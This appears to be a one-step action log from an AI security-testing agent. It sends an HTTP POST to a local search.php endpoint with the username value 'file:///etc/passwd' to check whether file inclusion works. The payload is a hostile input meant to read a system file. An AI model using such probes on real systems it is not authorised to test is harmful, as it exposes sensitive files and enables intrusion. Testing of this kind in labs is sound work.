# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试 file:// 协议完成最后向量

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 372B No results means file:// not processed; different response means file inclusion viable","directly_call_identifier":"test_file_protocol_search","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=file:///etc/passwd","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"human_readable_thought":"测试 file:// 协议完成最后向量"}
```

